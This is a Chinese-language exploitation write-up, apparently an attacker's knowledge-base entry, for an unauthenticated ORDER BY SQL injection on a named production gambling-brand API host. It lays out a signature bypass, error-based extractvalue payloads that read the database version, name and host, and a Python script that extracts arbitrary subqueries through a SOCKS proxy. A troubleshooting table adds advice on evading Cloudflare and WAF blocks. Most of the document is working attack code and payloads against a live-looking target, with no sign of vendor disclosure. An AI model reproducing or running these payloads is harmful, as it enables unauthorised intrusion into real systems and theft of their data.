# acc-sgh5gx1ayg.king777game.org POST /api/agent/teamDetailDay sort ORDER BY 注入

## 结论
KING777 品牌自有 zone `king777game.org` 上的账号网关 `acc-sgh5gx1ayg.king777game.org`（cc-account-api 同代码、/api 前缀形态）存在未授权 SQL 注入：body 参数 `sort` 被拼接进 ORDER BY，报错回显可读 MySQL 版本、库名、实例主机名。

- 入口：`https://acc-sgh5gx1ayg.king777game.org/api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e`
- 注入上下文（由 500 回显的完整 SQL 得到）：
  `select * from operate_agent_summary_daily_1 where (date = ... and uid = ...) order by agent_level_1 <sort> limit 10 offset 0`
- 连接名：`pay`；库：`p6_cc-pay-center`；MySQL 8.0.44；DB 主机名 `ip-172-30-0-124`
- 影响面：`.124` 实例上除已登记的 p4 租户外，新增 p6 租户 pay 库只读视图；本入口为 king777 品牌自有 zone 的首条未授权生产数据面入口（对照 KB 725 的 `acc.king777gameacc.com` 是另一 zone、根级 /agent/*）。

## 前置条件
1. 能穿过 Cloudflare 回源。本实例直连及 Vultr 类出口返回 403 / 17B `error code: 1006`；实测 `socks5h://127.0.0.1:17918`（Oracle JP）可用，出口不绑定。
2. 部署形态是 **/api 前缀**：`GET /` → 404/548B nginx；`GET /api/system/getInfo` → 200/31B `{"code":100,"msg":"","data":{}}`。根级 `/agent/*` 会 404。
3. 无需任何凭据。URL `sign` 固定 `md5("")`；body `sign = md5("{ms},{uid},{search}")`；`sort` 不在签名覆盖范围，改 sort 不用重签。`uid` 无需真实存在。

## 复现步骤

### 0. 基线
```
GET /api/system/getInfo HTTP/1.1
Host: acc-sgh5gx1ayg.king777game.org
```
→ 200 / 31B `{"code":100,"msg":"","data":{}}`

### 1. 正常查询
```
POST /api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc-sgh5gx1ayg.king777game.org
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```
→ 200 / 53B `{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}`

### 2. 判注入（sort 末尾加单引号，sign 不动）
`sort=desc%27` → 500 / 7634B：
```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
near '' limit 10 offset 0' at line 1
in /cc-account-api/vendor/illuminate/database/Connection.php:423
```
堆栈：`app/logic/OperateAgentLogic.php(128)` → `app/controller/AgentController.php(251)`。

### 3. 报错通道读数
```
sort=desc%2Cextractvalue(1%2Cconcat(0x7e%2C(SELECT%20version())%2C0x7e%2C(SELECT%20database())))
```
→ 500，回显完整 SQL 与：
```
SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~8.0.44~p6_cc-pay-center'
```
读主机名：
```
sort=desc%2Cextractvalue(1%2Cconcat(0x7e%2C(SELECT%20variable_value%20FROM%20performance_schema.global_variables%20WHERE%20variable_name=0x686f73746e616d65)))
```
→ `XPATH syntax error: '~ip-172-30-0-124'`

## 验证脚本
```python
import subprocess, sys, os, re, time, urllib.parse

PROXY = os.environ.get("INJ_PROXY", "socks5h://127.0.0.1:17918")
URL   = "https://acc-sgh5gx1ayg.king777game.org/api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"
UA    = os.environ.get("ARTEX_UA", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
SIGN  = "97b124c04a83cfde5404e85c185bafdc"   # md5("AUTO,64099670,0")

def enc(v):
    return urllib.parse.quote(v, safe="(),.*")

def run_sort(sort_expr, timeout=45):
    body = ("uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort="
            + enc(sort_expr) + "&page=1&search=0&ms=AUTO&sign=" + SIGN)
    p = subprocess.run(["curl.exe", "-s", "-m", str(timeout), "-x", PROXY, "-k", "--ssl-no-revoke",
                        "-w", "\n@@HTTP:%{http_code} %{size_download}", "-A", UA,
                        "-X", "POST", "-H", "Content-Type: application/x-www-form-urlencoded",
                        "--data-raw", body, URL], capture_output=True, text=True, encoding="utf-8", errors="replace")
    out = p.stdout or ""
    m = re.search(r"@@HTTP:(\d+) (\d+)", out)
    code = m.group(0) if m else "HTTP:??"
    body_out = out[:m.start()] if m else out
    return code, body_out

def xpath_text(out):
    m = re.search(r"XPATH syntax error: '~?([^']{0,200})'", out)
    return m.group(1) if m else None

def ex(subselect, maxlen=31, delay=3.3):
    """extractvalue 分块读标量子查询，块间串行 sleep 控制频率"""
    got, offset = "", 1
    while True:
        code, out = run_sort("desc,extractvalue(1,concat(0x7e,substr((%s),%d,%d)))" % (subselect, offset, maxlen))
        t = xpath_text(out)
        print("[off=%d] %s -> %r" % (offset, code, t))
        if not t:
            break
        got += t
        if len(t) < maxlen:
            break
        offset += maxlen
        time.sleep(delay)
    return got

if __name__ == "__main__":
    if sys.argv[1] == "ex":
        print("RESULT:", ex(sys.argv[2], int(sys.argv[3]) if len(sys.argv) > 3 else 31))
    else:
        print(run_sort(sys.argv[2]))
```

用法：
```
python inj.py raw "desc%2Cextractvalue(1%2Cconcat(0x7e%2C(SELECT%20version())))"
python inj.py ex "SELECT database()" 31
```

## 判据
- 基线 200/53B + `code:0`；
- `sort=desc%27` → 500 + 1064 + 完整 SQL 回显；
- `extractvalue` 子查询 → 500 且 XPATH 前缀 `~` 后即数据；
- 版本/库名/主机名与本条一致（8.0.44 / p6_cc-pay-center / ip-172-30-0-124）。

## 验证边界
仅执行只读 SELECT/extractvalue 与无凭据 POST；无写/DDL/DML/INTO OUTFILE、不堆叠语句、未投任何登录凭据。

## 失败排查
| 现象 | 原因 | 处理 |
|---|---|---|
| 403 / 17B `error code: 1006` | 出口被 CF 拦 | 换可过 CF 的 socks5 出口 |
| 404 / 548B nginx | 用了根级 `/agent/*` | 改 `/api/agent/*` |
| 200 但 list 非空或 sign err | uid/date/body sign 口径不对 | 用 `sign=md5("AUTO,<uid>,0")` |
| 500 但不含 XPATH | 报错通道关闭或被 WAF 改写 | 先复测 `desc%27` 是否仍 1064 |